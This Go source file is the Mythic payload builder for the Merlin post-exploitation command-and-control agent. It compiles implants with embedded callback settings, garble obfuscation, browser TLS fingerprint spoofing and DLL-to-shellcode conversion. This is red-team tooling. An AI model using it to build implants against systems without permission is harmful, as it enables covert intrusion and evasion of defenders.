/*
Merlin is a post-exploitation command and control framework.

This file is part of Merlin.
Copyright (C) 2023  Russel Van Tuyl

Merlin is free software: you can redistribute it and/or modify it under the terms of the GNU General Public License as
published by the Free Software Foundation, either version 3 of the License, or any later version.

Merlin is distributed in the hope that it will be useful, but WITHOUT ANY WARRANTY; without even the implied warranty of
MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the GNU General Public License for more details.

You should have received a copy of the GNU General Public License along with Merlin.  If not, see <http://www.gnu.org/licenses/>.
*/

// Package build contains the functions Mythic needs to build a Merlin Agent
package build

import (
	// Standard
	"fmt"
	"net/url"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"time"

	// Mythic
	structs "github.com/MythicMeta/MythicContainer/agent_structs"
	"github.com/MythicMeta/MythicContainer/logging"
	"github.com/MythicMeta/MythicContainer/mythicrpc"

	// Internal
	"github.com/MythicAgents/merlin/Payload_Type/merlin/container/pkg/srdi"
)

var debugInfo = false

// Build is the function Mythic calls to compile the Merlin Agent
func Build(msg structs.PayloadBuildMessage) (response structs.PayloadBuildResponse) {
	pkg := "mythic/container/payload/build/Build()"
	response.PayloadUUID = msg.PayloadUUID
	response.UpdatedCommandList = &msg.CommandList

	if debugInfo {
		fmt.Printf("[DEBUG] Build(): C2 profile count: %d\n", len(msg.C2Profiles))
	}

	// Validate C2 Profile
	if len(msg.C2Profiles) != 1 {
		err := fmt.Errorf("%s: expected one C2Profile but received %d", pkg, len(msg.C2Profiles))
		response.BuildStdErr = err.Error()
		logging.LogError(err, "returning with error")
		return
	}
	nativeProfile := msg.C2Profiles[0].Name == "merlin_c2"
	if !nativeProfile && msg.C2Profiles[0].Name != "http" {
		response.BuildStdErr = "unsupported C2 profile"
		return
	}

	// AESPSK key provides a value of map[string]interface{}
	// Has keys: dec_key, enc_key, value (e.g., aes256_hmac)
	crypto, ok := msg.C2Profiles[0].Parameters["AESPSK"]
	if !ok && !nativeProfile {
		err := fmt.Errorf("%s: the 'AESPSK' key was not found in the C2Profiles' parameters map", pkg)
		response.BuildStdErr = err.Error()
		logging.LogError(err, "returning with error")
		return
	}

	// Encryption Type
	encType := ""
	if !nativeProfile {
		encType = crypto.(map[string]interface{})["value"].(string)
	}

	// Encryption Key
	var psk interface{}
	if encType == "aes256_hmac" {
		psk, ok = crypto.(map[string]interface{})["enc_key"]
		if !ok {
			err := fmt.Errorf("%s: the 'enc_key' key was not found in the C2Profiles' parameters AESPSK map", pkg)
			response.BuildStdErr = err.Error()
			logging.LogError(err, "returning with error")
			return
		}
	}

	// The 'headers' key provides a value of map[string]interface{}
	// The key is the name of the header (e.g., Host, User-Agent)
	v, ok := msg.C2Profiles[0].Parameters["headers"]
	if !ok {
		err := fmt.Errorf("%s: the 'headers' key was not found in the C2Profiles' parameters map", pkg)
		response.BuildStdErr = err.Error()
		logging.LogError(err, "returning with error")
		return
	}
	headers := v.(map[string]interface{})

	// Port
	v, ok = msg.C2Profiles[0].Parameters["callback_port"]
	if !ok {
		err := fmt.Errorf("%s: the 'callback_port' key was not found in the C2Profiles' parameters map", pkg)
		response.BuildStdErr = err.Error()
		logging.LogError(err, "returning with error")
		return
	}
	port := v.(float64)

	v, ok = msg.C2Profiles[0].Parameters["killdate"]
	if !ok {
		err := fmt.Errorf("%s: the 'killdate' key was not found in the C2Profiles' parameters map", pkg)
		response.BuildStdErr = err.Error()
		logging.LogError(err, "returning with error")
		return
	}
	// 2024-03-14 <- What Mythic provides
	kill, err := time.Parse(time.RFC3339, fmt.Sprintf("%sT00:00:00.000Z", v.(string)))
	if err != nil {
		err = fmt.Errorf("%s: there was an error parsing the killdate '%s': %s", pkg, v, err)
		response.BuildStdErr = fmt.Sprintf("Build: there was an error parsing the killdate \"%s\": %s", v, err)
		logging.LogError(err, "returning with error")
		return
	}

	v, ok = msg.C2Profiles[0].Parameters["callback_interval"]
	if !ok {
		err = fmt.Errorf("%s: the 'callback_interval' key was not found in the C2Profiles' parameters map", pkg)
		response.BuildStdErr = err.Error()
		logging.LogError(err, "returning with error")
		return
	}
	sleep := v.(float64)

	v, ok = msg.C2Profiles[0].Parameters["callback_jitter"]
	if !ok {
		err = fmt.Errorf("%s: the 'callback_jitter' key was not found in the C2Profiles' parameters map", pkg)
		response.BuildStdErr = err.Error()
		logging.LogError(err, "returning with error")
		return
	}
	jitter := v.(float64)

	skew := (jitter / 100) * (sleep * 1000)

	host, ok := msg.C2Profiles[0].Parameters["callback_host"]
	if !ok {
		err = fmt.Errorf("%s: the 'callback_host' key was not found in the C2Profiles' parameters map", pkg)
		response.BuildStdErr = err.Error()
		logging.LogError(err, "returning with error")
		return
	}

	post, ok := msg.C2Profiles[0].Parameters["post_uri"]
	if !ok {
		err = fmt.Errorf("%s: the 'post_uri' key was not found in the C2Profiles' parameters map", pkg)
		response.BuildStdErr = err.Error()
		logging.LogError(err, "returning with error")
		return
	}
	var nativeProtocol, nativePSK, nativeTransforms, nativeAuth string
	if nativeProfile {
		nativeProtocol, nativePSK, nativeTransforms, nativeAuth, err = nativeParameters(msg.C2Profiles[0].Parameters)
		if err != nil {
			response.BuildStdErr = err.Error()
			return
		}
	}

	proxyHost, ok := msg.C2Profiles[0].Parameters["proxy_host"]
	if !ok {
		err = fmt.Errorf("%s: the 'proxy_host' key was not found in the C2Profiles' parameters map", pkg)
		response.BuildStdErr = err.Error()
		logging.LogError(err, "returning with error")
		return
	}

	proxyPort, ok := msg.C2Profiles[0].Parameters["proxy_port"]
	if !ok {
		err = fmt.Errorf("%s: the 'proxy_port' key was not found in the C2Profiles' parameters map", pkg)
		response.BuildStdErr = err.Error()
		logging.LogError(err, "returning with error")
		return
	}

	// Validate BuildParameters
	verbose, err := msg.GetBooleanArg("verbose")
	if err != nil {
		err = fmt.Errorf("%s: there was an error getting the 'verbose' key from the BuildParameter's map: %s", pkg, err)
		response.BuildStdErr = err.Error()
		logging.LogError(err, "returning with error")
		return
	}

	debug, err := msg.GetBooleanArg("debug")
	if err != nil {
		err = fmt.Errorf("%s: there was an error getting the 'debug' key from the BuildParameter's map: %s", pkg, err)
		response.BuildStdErr = err.Error()
		logging.LogError(err, "returning with error")
		return
	}

	arch, err := msg.GetStringArg("arch")
	if err != nil {
		err = fmt.Errorf("%s: there was an error getting the 'arch' key from the BuildParameter's map: %s", pkg, err)
		response.BuildStdErr = err.Error()
		logging.LogError(err, "returning with error")
		return
	}

	mode, err := msg.GetStringArg("buildmode")
	if err != nil {
		err = fmt.Errorf("%s: there was an error getting the 'buildmode' key from the BuildParameter's map: %s", pkg, err)
		response.BuildStdErr = err.Error()
		logging.LogError(err, "returning with error")
		return
	}

	httpClient, err := msg.GetStringArg("httpClient")
	if err != nil {
		err = fmt.Errorf("%s: there was an error getting the 'httpClient' key from the BuildParameter's map: %s", pkg, err)
		response.BuildStdErr = err.Error()
		logging.LogError(err, "returning with error")
		return
	}

	maxArg, err := msg.GetStringArg("maxretry")
	if err != nil {
		err = fmt.Errorf("%s: there was an error getting the 'maxretry' key from the BuildParameter's map: %s", pkg, err)
		response.BuildStdErr = err.Error()
		logging.LogError(err, "returning with error")
		return
	}

	padding, err := msg.GetStringArg("padding")
	if err != nil {
		err = fmt.Errorf("%s: there was an error getting the 'padding' key from the BuildParameter's map: %s", pkg, err)
		response.BuildStdErr = err.Error()
		logging.LogError(err, "returning with error")
		return
	}

	tls, err := tlsFlags(msg)
	if err != nil {
		err = fmt.Errorf("%s: %s", pkg, err)
		response.BuildStdErr = err.Error()
		logging.LogError(err, "returning with error")
		return
	}

	garble, err := msg.GetBooleanArg("garble")
	if err != nil {
		err = fmt.Errorf("%s: there was an error getting the 'garble' key from the BuildParameter's map: %s", pkg, err)
		response.BuildStdErr = err.Error()
		logging.LogError(err, "returning with error")
		return
	}

	switch msg.SelectedOS {
	case structs.SUPPORTED_OS_MACOS:
		msg.SelectedOS = "darwin"
	default:
		msg.SelectedOS = strings.ToLower(msg.SelectedOS)
	}

	// The winhttp and wininet HTTP clients are only available on Windows
	if msg.SelectedOS != "windows" && httpClient != "go" {
		err = fmt.Errorf("%s: the '%s' HTTP client is only available for Windows agents. Use the 'go' HTTP client", pkg, httpClient)
		response.BuildStdErr = err.Error()
		logging.LogError(err, "returning with error")
		return
	}
	if nativeProfile && nativeProtocol != "http" && nativeProtocol != "https" && httpClient != "go" {
		response.BuildStdErr = "native HTTP/2 and HTTP/3 require the Go HTTP client"
		return
	}

	// Golang LDFLAGS https://pkg.go.dev/cmd/link
	ldflags := "-s -w"
	ldflags += fmt.Sprintf(" -X \"main.payloadID=%s\"", msg.PayloadUUID)
	ldflags += fmt.Sprintf(" -X \"main.profile=%s\"", msg.C2Profiles[0].Name)
	ldflags += fmt.Sprintf(" -X \"main.httpClient=%s\"", httpClient)
	ldflags += fmt.Sprintf(" -X \"main.url=%s:%d/%s\"", host, int(port), post)
	if nativeProfile {
		ldflags += fmt.Sprintf(" -X \"main.protocol=%s\" -X \"main.auth=%s\" -X \"main.psk=%s\" -X \"main.transforms=%s\"", nativeProtocol, nativeAuth, nativePSK, nativeTransforms)
	} else {
		switch encType {
		case "aes256_hmac":
			ldflags += fmt.Sprintf(" -X \"main.psk=%s\"", psk)
			ldflags += " -X \"main.transforms=mythic,aes\""
		case "none":
			ldflags += " -X \"main.transforms=mythic\""
		}
	}

	var customHeaders string
	for header, data := range headers {
		switch strings.ToLower(header) {
		case "host":
			ldflags += fmt.Sprintf(" -X \"main.host=%s\"", data)
		case "user-agent":
			ldflags += fmt.Sprintf(" -X \"main.useragent=%s\"", data)
		default:
			// Do nothing the Merlin agent used with Mythic is not programmed to take extra headers at this time
			customHeaders += fmt.Sprintf("%s: %s\n", header, data)
		}
	}
	if customHeaders != "" {
		ldflags += fmt.Sprintf(" -X \"main.headers=%s\"", customHeaders)
	}

	ldflags += fmt.Sprintf(" -X \"main.sleep=%ds\"", int(sleep))
	ldflags += fmt.Sprintf(" -X \"main.skew=%d\"", int(skew))
	ldflags += fmt.Sprintf(" -X \"main.killdate=%d\"", kill.Unix())
	ldflags += fmt.Sprintf(" -X \"main.maxretry=%s\"", maxArg)
	ldflags += fmt.Sprintf(" -X \"main.padding=%s\"", padding)
	ldflags += fmt.Sprintf(" -X \"main.verbose=%t\"", verbose)
	ldflags += fmt.Sprintf(" -X \"main.debug=%t\"", debug)
	ldflags += tls
	if proxyHost != "" {
		ldflags += fmt.Sprintf(" -X \"main.proxy=%s:%s\"", proxyHost, proxyPort)
	}

	if msg.SelectedOS == "windows" && mode == "default" && !verbose && !debug {
		ldflags += " -H=windowsgui"
	}
	ldflags += " -buildid="

	// Determine build tags
	tags := nativeBuildTags(nativeProfile, nativeProtocol, httpClient, mode)

	// Setup Go command
	goArgs := []string{"build", "-o", "merlin.bin"}
	if mode == "shared" || mode == "raw" {
		// https://man7.org/linux/man-pages/man1/gcc.1.html
		// ldflags += " -linkmode external -extldflags=-static -extldflags=-shared"
		goArgs = append(goArgs, []string{"-buildmode=c-shared", "-ldflags", ldflags, tags, "."}...)
	} else {
		goArgs = append(goArgs, []string{"-buildmode=default", "-ldflags", ldflags, tags, "main.go"}...)
	}

	bin := "go"
	if garble {
		bin = "garble"
		goArgs = append([]string{"-tiny", "-literals", "-seed", "random"}, goArgs...)
	}

	if debugInfo {
		fmt.Printf("[DEBUG]Build(): command: %s %s\n", bin, safeBuildArgs(goArgs))
	}

	// Tell Mythic we're done with configuration
	resp, err := mythicrpc.SendMythicRPCPayloadUpdateBuildStep(
		mythicrpc.MythicRPCPayloadUpdateBuildStepMessage{
			PayloadUUID: msg.PayloadUUID,
			StepName:    "Configuring",
			StepStdout:  fmt.Sprintf("Successfully configured\n%s", safeBuildArgs(goArgs)),
			StepStderr:  "",
			StepSuccess: true,
		},
	)
	if err != nil {
		err = fmt.Errorf("%s: there was an error sending the MythicRPCPayloadUpdateBuildStepMessage RPC message: %s, %s", pkg, err, resp.Error)
		logging.LogError(err, "returning with error")
		// Do not return, keep going
	}

	// Build the payload
	// 	Set GO environment variables
	err = os.Setenv("GOOS", msg.SelectedOS)
	if err != nil {
		response.BuildMessage = "there was an error compiling the agent"
		response.BuildStdErr = fmt.Sprintf("there was an error setting the GOOS environment variable to %s: %s", msg.SelectedOS, err)
		resp, err = mythicrpc.SendMythicRPCPayloadUpdateBuildStep(
			mythicrpc.MythicRPCPayloadUpdateBuildStepMessage{
				PayloadUUID: msg.PayloadUUID,
				StepName:    "Compiling",
				StepStdout:  "",
				StepStderr:  fmt.Sprintf("there was an error setting the GOOS environment variable to %s: %s", msg.SelectedOS, err),
				StepSuccess: false,
			},
		)
		if err != nil {
			err = fmt.Errorf("%s: there was an error sending the MythicRPCPayloadUpdateBuildStepMessage RPC message: %s, %s", pkg, err, resp.Error)
			logging.LogError(err, "continuing")
			// Do not return, keep going
		}
		return
	}
	err = os.Setenv("GOARCH", arch)
	if err != nil {
		response.BuildMessage = "there was an error compiling the agent"
		response.BuildStdErr = fmt.Sprintf("there was an error setting the GOARCH environment variable to %s: %s", arch, err)
		resp, err = mythicrpc.SendMythicRPCPayloadUpdateBuildStep(
			mythicrpc.MythicRPCPayloadUpdateBuildStepMessage{
				PayloadUUID: msg.PayloadUUID,
				StepName:    "Compiling",
				StepStdout:  "",
				StepStderr:  fmt.Sprintf("there was an error setting the GOARCH environment variable to %s: %s", arch, err),
				StepSuccess: false,
			},
		)
		if err != nil {
			err = fmt.Errorf("%s: there was an error sending the MythicRPCPayloadUpdateBuildStepMessage RPC message: %s, %s", pkg, err, resp.Error)
			logging.LogError(err, "returning with error")
			// Do not return, keep going
		}
		return
	}

	// CGO and CC
	if mode == "shared" || mode == "raw" {
		err = os.Setenv("CGO_ENABLED", "1")
		defer func() {
			err = os.Unsetenv("CGO_ENABLED")
			if err != nil {
				logging.LogError(err, "there was an error unsetting the 'CGO_ENABLED' environment variable")
			}
		}()
		if err != nil {
			response.BuildMessage = "there was an error compiling the agent"
			response.BuildStdErr = fmt.Sprintf("there was an error setting the 'CGO_ENABLED' environment variable to '1': %s", err)
			resp, err = mythicrpc.SendMythicRPCPayloadUpdateBuildStep(
				mythicrpc.MythicRPCPayloadUpdateBuildStepMessage{
					PayloadUUID: msg.PayloadUUID,
					StepName:    "Compiling",
					StepStdout:  "",
					StepStderr:  fmt.Sprintf("there was an error setting the 'CGO_ENABLED' environment variable to '1': %s", err),
					StepSuccess: false,
				},
			)
			if err != nil {
				err = fmt.Errorf("%s: there was an error sending the MythicRPCPayloadUpdateBuildStepMessage RPC message: %s, %s", pkg, err, resp.Error)
				logging.LogError(err, "returning with error")
				// Do not return, keep going
			}
			return
		}

		// https://pkg.go.dev/cmd/cgo
		if msg.SelectedOS == "windows" {
			cc := "x86_64-w64-mingw32-gcc"
			if arch == "386" {
				cc = "i686-w64-mingw32-gcc"
			}
			err = os.Setenv("CC", cc)
			defer func() {
				err = os.Unsetenv("CC")
				if err != nil {
					logging.LogError(err, "there was an error unsetting the 'CC' environment variable")
				}
			}()
			if err != nil {
				response.BuildMessage = "there was an error compiling the agent"
				response.BuildStdErr = fmt.Sprintf("there was an error setting the 'CC' environment variable to 'x86_64-w64-mingw32-gcc\"': %s", err)
				resp, err = mythicrpc.SendMythicRPCPayloadUpdateBuildStep(
					mythicrpc.MythicRPCPayloadUpdateBuildStepMessage{
						PayloadUUID: msg.PayloadUUID,
						StepName:    "Compiling",
						StepStdout:  "",
						StepStderr:  fmt.Sprintf("there was an error setting the 'CC' environment variable to 'x86_64-w64-mingw32-gcc\"': %s", err),
						StepSuccess: false,
					},
				)
				if err != nil {
					err = fmt.Errorf("%s: there was an error sending the MythicRPCPayloadUpdateBuildStepMessage RPC message: %s, %s", pkg, err, resp.Error)
					logging.LogError(err, "returning with error")
					// Do not return, keep going
				}
				return
			}
		}
	}

	// Use Go and build the payload
	cmd := exec.Command(bin, goArgs...)
	cmd.Dir = filepath.Join("/", "Mythic", "agent")
	stdOut, err := cmd.CombinedOutput()
	response.BuildStdOut = fmt.Sprintf("%s\nBuild: %s", redactBuildOutput(string(stdOut), nativePSK), bin)
	for _, v = range safeBuildArgs(goArgs) {
		response.BuildStdOut += fmt.Sprintf(" %s", v)
	}
	response.BuildStdOut += "\n\n"
	logging.LogInfo(response.BuildStdOut)
	if err != nil {
		response.BuildMessage += "there was an error compiling the agent"
		response.BuildStdErr = err.Error()
		logging.LogError(err, "returning with error")
		resp, err = mythicrpc.SendMythicRPCPayloadUpdateBuildStep(
			mythicrpc.MythicRPCPayloadUpdateBuildStepMessage{
				PayloadUUID: msg.PayloadUUID,
				StepName:    "Compiling",
				StepStdout:  redactBuildOutput(string(stdOut), nativePSK),
				StepStderr:  err.Error(),
				StepSuccess: false,
			},
		)
		if err != nil {
			err = fmt.Errorf("%s: there was an error sending the MythicRPCPayloadUpdateBuildStepMessage RPC message: %s, %s", pkg, err, resp.Error)
			logging.LogError(err, "returning with error")
			// Do not return, keep going
		}
		return
	}
	resp, err = mythicrpc.SendMythicRPCPayloadUpdateBuildStep(
		mythicrpc.MythicRPCPayloadUpdateBuildStepMessage{
			PayloadUUID: msg.PayloadUUID,
			StepName:    "Compiling",
			StepStdout:  fmt.Sprintf("STDOUT: %s\nCommand: %s", redactBuildOutput(string(stdOut), nativePSK), safeBuildArgs(goArgs)),
			StepStderr:  fmt.Sprintf("%s", err),
			StepSuccess: true,
		},
	)
	if err != nil {
		err = fmt.Errorf("%s: there was an error sending the MythicRPCPayloadUpdateBuildStepMessage RPC message: %s, %s", pkg, err, resp.Error)
		logging.LogError(err, "continuing")
		// Do not return, keep going
	}

	// Read the payload file into memory
	payload, err := os.ReadFile(filepath.Join("/", "Mythic", "agent", "merlin.bin"))
	if err != nil {
		response.BuildMessage = "Failed to find final payload"
		response.BuildStdErr = err.Error()
		resp, err = mythicrpc.SendMythicRPCPayloadUpdateBuildStep(
			mythicrpc.MythicRPCPayloadUpdateBuildStepMessage{
				PayloadUUID: msg.PayloadUUID,
				StepName:    "Returning",
				StepStdout:  redactBuildOutput(string(stdOut), nativePSK),
				StepStderr:  err.Error(),
				StepSuccess: false,
			},
		)
		if err != nil {
			err = fmt.Errorf("%s: there was an error sending the MythicRPCPayloadUpdateBuildStepMessage RPC message: %s, %s", pkg, err, resp.Error)
			logging.LogError(err, "returning with error")
		}
		return
	}

	// Convert DLL to Shellcode
	if msg.SelectedOS == "windows" && mode == "raw" {
		payload = srdi.DLLToReflectiveShellcode(payload, "Run", true, "")
	}

	response.Success = true
	response.Payload = &payload

	return
}

func nativeBuildTags(nativeProfile bool, protocol, httpClient, mode string) string {
	tags := "-tags=mythic"
	if nativeProfile {
		switch protocol {
		case "h2", "h2c":
			tags += ",http2"
		case "http3":
			tags += ",http3"
		}
	}
	// The "go" HTTP client is always included, so there is no tag to add for it.
	if strings.ToLower(httpClient) == "winhttp" {
		tags += ",winhttp"
	}
	if mode == "shared" || mode == "raw" {
		tags += ",shared"
	}
	return tags
}

// nativeParameters validates the transport and wire settings before they reach linker flags.
func nativeParameters(p map[string]interface{}) (protocol, psk, transforms, auth string, err error) {
	get := func(name string) (string, error) {
		v, ok := p[name].(string)
		if !ok || v == "" {
			return "", fmt.Errorf("merlin_c2 requires %s", name)
		}
		if strings.ContainsAny(v, "\"\\\r\n\x00") {
			return "", fmt.Errorf("invalid %s", name)
		}
		return v, nil
	}
	if protocol, err = get("protocol"); err != nil {
		return
	}
	if psk, err = get("native_psk"); err != nil {
		return
	}
	if transforms, err = get("transforms"); err != nil {
		return
	}
	if auth, err = get("authenticator"); err != nil {
		return
	}
	allowed := map[string]bool{"http": true, "https": true, "h2": true, "h2c": true, "http3": true}
	if !allowed[protocol] {
		err = fmt.Errorf("invalid native protocol %q", protocol)
		return
	}
	if auth != "opaque" && auth != "none" {
		err = fmt.Errorf("invalid native authenticator %q", auth)
		return
	}
	for _, t := range strings.Split(transforms, ",") {
		if !map[string]bool{"aes": true, "base64-byte": true, "base64-string": true, "gob-base": true, "gob-string": true, "hex-byte": true, "hex-string": true, "jwe": true, "rc4": true, "xor": true}[t] {
			err = fmt.Errorf("invalid native transform %q", t)
			return
		}
	}
	if !strings.HasSuffix(transforms, "gob-base") {
		err = fmt.Errorf("native transforms must end in gob-base")
		return
	}
	port, ok := p["callback_port"].(float64)
	if !ok || port < 1 || port > 65535 || port != float64(int(port)) {
		err = fmt.Errorf("invalid callback_port")
		return
	}
	host, hostErr := get("callback_host")
	if hostErr != nil {
		err = hostErr
		return
	}
	u, parseErr := url.Parse(host)
	if parseErr != nil || u.Host == "" || u.Hostname() == "" || u.Port() != "" || u.User != nil || u.Path != "" || u.RawPath != "" || u.RawQuery != "" || u.Fragment != "" || u.Opaque != "" {
		err = fmt.Errorf("invalid callback_host")
		return
	}
	want := "http"
	if protocol == "https" || protocol == "h2" || protocol == "http3" {
		want = "https"
	}
	if u.Scheme != want {
		err = fmt.Errorf("protocol %s requires %s callback_host", protocol, want)
		return
	}
	for name, value := range p {
		switch v := value.(type) {
		case string:
			if strings.ContainsAny(v, "\"\\\r\n\x00") {
				err = fmt.Errorf("invalid %s", name)
				return
			}
		case map[string]interface{}:
			for k, raw := range v {
				if name == "headers" && strings.EqualFold(strings.TrimSpace(k), "X-Mythic-Payload-UUID") {
					err = fmt.Errorf("X-Mythic-Payload-UUID is reserved for Mythic's build identity")
					return
				}
				str, ok := raw.(string)
				if !ok || strings.ContainsAny(k+str, "\"\\\r\n\x00") {
					err = fmt.Errorf("invalid %s", name)
					return
				}
			}
		}
	}
	return
}

// safeBuildArgs removes linker settings, which include the native PSK, from diagnostics.
func safeBuildArgs(args []string) []string {
	safe := append([]string(nil), args...)
	for i := 0; i < len(safe)-1; i++ {
		if safe[i] == "-ldflags" {
			safe[i+1] = "[redacted linker settings]"
			i++
		}
	}
	return safe
}

func redactBuildOutput(output, secret string) string {
	if secret == "" {
		return output
	}
	return strings.ReplaceAll(output, secret, "[redacted]")
}

// tlsFlags reads the payload's ja3 and parrot build parameters and returns the linker flags that compile them into the
// Agent. An empty parameter adds nothing. When both are set, the Agent uses the JA3 string. The Agent's parrot client
// always starts TLS, so a parrot is refused unless the payload calls back to an https:// host.
func tlsFlags(msg structs.PayloadBuildMessage) (string, error) {
	var flags string
	host := fmt.Sprint(msg.C2Profiles[0].Parameters["callback_host"])
	for _, name := range []string{"ja3", "parrot"} {
		value, err := msg.GetStringArg(name)
		if err != nil {
			return "", fmt.Errorf("there was an error getting the '%s' key from the BuildParameter's map: %s", name, err)
		}
		if name == "parrot" && value != "" && !strings.HasPrefix(host, "https://") {
			return "", fmt.Errorf("the 'parrot' build parameter requires an https:// callback host but this payload uses '%s'. Clear the parrot or use https://", host)
		}
		if value != "" {
			flags += fmt.Sprintf(" -X \"main.%s=%s\"", name, value)
		}
	}
	return flags, nil
}

func NewPayload() (structs.PayloadType, error) {
	payload := structs.PayloadType{
		Name:                                   "merlin",
		FileExtension:                          "",
		Author:                                 "Russel Van Tuyl @Ne0nd0g",
		SupportedOS:                            []string{structs.SUPPORTED_OS_WINDOWS, structs.SUPPORTED_OS_LINUX, structs.SUPPORTED_OS_MACOS, "freebsd", "openbsd", "solaris"},
		Wrapper:                                false,
		CanBeWrappedByTheFollowingPayloadTypes: []string{"service_wrapper", "scarecrow_wrapper"},
		SupportsDynamicLoading:                 false,
		Description:                            "A port of Merlin from https://www.github.com/Ne0nd0g/merlin to Mythic",
		SupportedC2Profiles:                    []string{"http", "merlin_c2"},
		MythicEncryptsData:                     true,
	}

	// Create the build parameters

	// VERBOSE
	verbose, err := newBuildParameterBoolQuick("verbose", "Enable agent verbose output to STDOUT", false, false)
	if err != nil {
		return structs.PayloadType{}, fmt.Errorf("NewPayload(): %s", err)
	}
	payload.BuildParameters = append(payload.BuildParameters, verbose)

	// DEBUG
	debug, err := newBuildParameterBoolQuick("debug", "Enable agent debug messages to STDOUT", false, false)
	if err != nil {
		return structs.PayloadType{}, fmt.Errorf("NewPayload(): %s", err)
	}
	payload.BuildParameters = append(payload.BuildParameters, debug)

	// ARCHITECTURE
	arch, err := newBuildParameterChooseOneQuick("arch", "What architecture will the agent be executed on?", false, []string{"amd64", "386", "arm", "arm64", "mips", "mips64"}, "amd64")
	if err != nil {
		return structs.PayloadType{}, fmt.Errorf("NewPayload(): %s", err)
	}
	payload.BuildParameters = append(payload.BuildParameters, arch)

	// MAX RETRY
	maxRetry, err := newBuildParameterStringQuick("maxretry", "How many times can the Agent fail to check in before it exits?", "7", false)
	if err != nil {
		return structs.PayloadType{}, fmt.Errorf("NewPayload(): %s", err)
	}
	payload.BuildParameters = append(payload.BuildParameters, maxRetry)

	// PADDING
	padding, err := newBuildParameterStringQuick("padding", "What is the maximum size of the random amount of data added to each message as padding?", "4096", false)
	if err != nil {
		return structs.PayloadType{}, fmt.Errorf("NewPayload(): %s", err)
	}
	payload.BuildParameters = append(payload.BuildParameters, padding)

	// JA3
	ja3, err := newBuildParameterStringQuick("ja3", "The JA3 string of the TLS configuration the agent should use", "", false)
	if err != nil {
		return structs.PayloadType{}, fmt.Errorf("NewPayload(): %s", err)
	}
	payload.BuildParameters = append(payload.BuildParameters, ja3)

	// GARBLE
	garble, err := newBuildParameterBoolQuick("garble", "Use Garble to obfuscate the output Go executable?", false, false)
	if err != nil {
		return structs.PayloadType{}, fmt.Errorf("NewPayload(): %s", err)
	}
	payload.BuildParameters = append(payload.BuildParameters, garble)

	// BUILD MODE
	description := "Payload build mode and output format. \nDEFAULT: exe, bin, etc., \nSHARED: dll, so., \nRAW: shellcode (windows)"
	mode, err := newBuildParameterChooseOneQuick("buildmode", description, false, []string{"default", "shared", "raw"}, "default")
	if err != nil {
		return structs.PayloadType{}, fmt.Errorf("NewPayload(): %s", err)
	}
	payload.BuildParameters = append(payload.BuildParameters, mode)

	// HTTP CLIENT
	httpClient := "HTTP client provider to use for the agent"
	client, err := newBuildParameterChooseOneQuick("httpClient", httpClient, false, []string{"go", "winhttp"}, "go")
	if err != nil {
		return structs.PayloadType{}, fmt.Errorf("NewPayload(): %s", err)
	}
	payload.BuildParameters = append(payload.BuildParameters, client)

	// PARROT
	choices := []string{"", "HelloGolang", "HelloRandomized", "HelloRandomizedALPN", "HelloRandomizedNoALPN", "HelloFirefox_Auto",
		"HelloFirefox_55", "HelloFirefox_56", "HelloFirefox_63", "HelloFirefox_65", "HelloFirefox_99",
		"HelloFirefox_102", "HelloFirefox_105", "HelloChrome_Auto", "HelloChrome_58", "HelloChrome_62",
		"HelloChrome_70", "HelloChrome_72", "HelloChrome_83", "HelloChrome_87", "HelloChrome_96",
		"HelloChrome_100", "HelloChrome_102", "HelloIOS_Auto", "HelloIOS_11_1", "HelloIOS_12_1", "HelloIOS_13",
		"HelloIOS_14", "HelloAndroid_11_OkHttp", "HelloEdge_Auto", "HelloEdge_85", "HelloEdge_106",
		"HelloSafari_Auto", "HelloSafari_16_0", "Hello360_Auto", "Hello360_7_5", "Hello360_11_0",
		"HelloQQ_Auto", "HelloQQ_11_1"}
	description = "Parrot a specific web browser using the https://github.com/refraction-networking/utls/ library. " +
		"DO NOT USE WITH PLAINTEXT HTTP, this is guarantees a TLS connection."
	parrot, err := newBuildParameterChooseOneQuick("parrot", description, false, choices, "")
	if err != nil {
		return structs.PayloadType{}, fmt.Errorf("NewPayload(): %s", err)
	}
	payload.BuildParameters = append(payload.BuildParameters, parrot)

	payload.BuildSteps = append(payload.BuildSteps, structs.BuildStep{Name: "Configuring", Description: "Cleaning up configuration values and generating the golang build command"})

	payload.BuildSteps = append(payload.BuildSteps, structs.BuildStep{Name: "Compiling", Description: "Compiling the agent"})
	payload.BuildSteps = append(payload.BuildSteps, structs.BuildStep{Name: "Returning", Description: "Sending the payload back to Mythic"})

	return payload, nil
}

func newBuildParameter(name string, description string, required bool, verifierRegex string, defaultValue interface{}, paramType structs.BuildParameterType, formatString string, randomize bool, isCryptType bool, choices []string, dictionaryChoices []structs.BuildParameterDictionary) (param structs.BuildParameter, err error) {
	// Ensure the name argument is not empty
	if name == "" {
		err = fmt.Errorf("newBuildParameter: the \"name\" argument must not be empty")
		return
	}

	param.Name = name
	param.Description = description
	param.Required = required
	param.VerifierRegex = verifierRegex
	param.DefaultValue = defaultValue
	param.ParameterType = paramType
	param.FormatString = formatString
	param.Randomize = randomize
	param.IsCryptoType = isCryptType
	param.Choices = choices
	param.DictionaryChoices = dictionaryChoices

	return
}

// newBuildParameterStringQuick creates a string BuildParameter type from limited information and returns it
func newBuildParameterStringQuick(name string, description string, defaultValue string, required bool) (param structs.BuildParameter, err error) {
	return newBuildParameter(
		name,
		description,
		required,
		"",
		defaultValue,
		structs.BUILD_PARAMETER_TYPE_STRING,
		"",
		false,
		false,
		[]string{},
		[]structs.BuildParameterDictionary{},
	)
}

func newBuildParameterBoolQuick(name string, description string, defaultValue bool, required bool) (param structs.BuildParameter, err error) {
	return newBuildParameter(
		name,
		description,
		required,
		"",
		defaultValue,
		structs.BUILD_PARAMETER_TYPE_BOOLEAN,
		"",
		false,
		false,
		[]string{},
		[]structs.BuildParameterDictionary{},
	)
}

func newBuildParameterChooseOneQuick(name string, description string, required bool, choices []string, defaultValue string) (param structs.BuildParameter, err error) {
	return newBuildParameter(
		name,
		description,
		required,
		"",
		defaultValue,
		structs.BUILD_PARAMETER_TYPE_CHOOSE_ONE,
		"",
		false,
		false,
		choices,
		[]structs.BuildParameterDictionary{},
	)
}
